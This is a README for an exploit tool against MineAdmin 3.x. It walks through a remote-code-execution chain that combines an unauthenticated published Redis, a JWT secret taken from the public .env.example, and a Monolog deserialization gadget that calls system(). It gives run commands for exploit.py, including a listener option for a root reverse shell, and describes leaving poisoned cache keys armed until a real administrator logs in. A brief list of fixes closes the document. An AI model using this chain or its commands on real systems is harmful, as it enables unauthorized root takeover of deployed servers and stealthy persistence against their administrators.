# mineadmin-rce

rce against mineadmin 3.x deployed with its own docker-compose. tested on
3.2.0 (latest release), php 8.2, official hyperf image, unmodified install.

three things stack:

1. hyperf's default cache config is RedisDriver + PhpSerializerPacker. every
   cache read is `unserialize($value)` with no `allowed_classes`. mineadmin
   ships this config as-is.
2. mineadmin caches user objects at `MineAdmin:<user id>` and reads that key
   on every authenticated request (user resolution).
3. the JWT signing secret is a literal in `.env.example`. the stock
   Dockerfile build does `cp .env.example .env`, the installer never
   regenerates it, nothing writes it. every deployment built the documented
   way accepts tokens signed with a secret that is in the public repo.

so:

```
SET MineAdmin:1 <serialized monolog gadget>     (redis, published, no auth)
sign {"iat","nbf","exp","jti":"1"} with the public secret
GET /admin/passport/getInfo with the forged bearer token
app unserializes the cache value inside the worker -> system(cmd)
```

the gadget is two nested `Monolog\Handler\FingersCrossedHandler` objects
with a `LogRecord` carrying the command. no object references itself, so
the destructor chain runs during the unserialize call itself instead of
waiting on gc. the command sits in `LogRecord::$formatted`, a real declared
property and the last one in `get_object_vars()` order, so the php 8.2
dynamic-property deprecation never fires and the framework error handler
(which converts deprecations to exceptions) has nothing to intercept. the
gadget chain ends in `processRecord()` calling
`system(end(get_object_vars($record)))`.

the http response is a normal 200. the payload runs before the app ever
sees the cache value.

## run

```
python3 exploit.py -t app.example.com:9501 -r redis.example.com:6379 --listener 10.0.0.5:1337
python3 exploit.py -t app:9501 -r redis:6379 --cmd id
```

stdlib only. the default container runs the server as root, so the shell is
root.

if the target rotated the JWT secret, pass `--secret <b64>` or drop it: a
rejected token is detected and the poisoned keys stay armed with no ttl
until a real user with a matching id makes any request. ids 1-100 are
poisoned by default, id 1 is the seeded superadmin.

## fix

- rotate JWT_SECRET on every deployment, and generate it at install time
  upstream
- stop publishing redis (and mysql root/root) in the default compose
- hyperf: `unserialize($data, ['allowed_classes' => []])` in the cache
  packer, or a non-serializing default packer
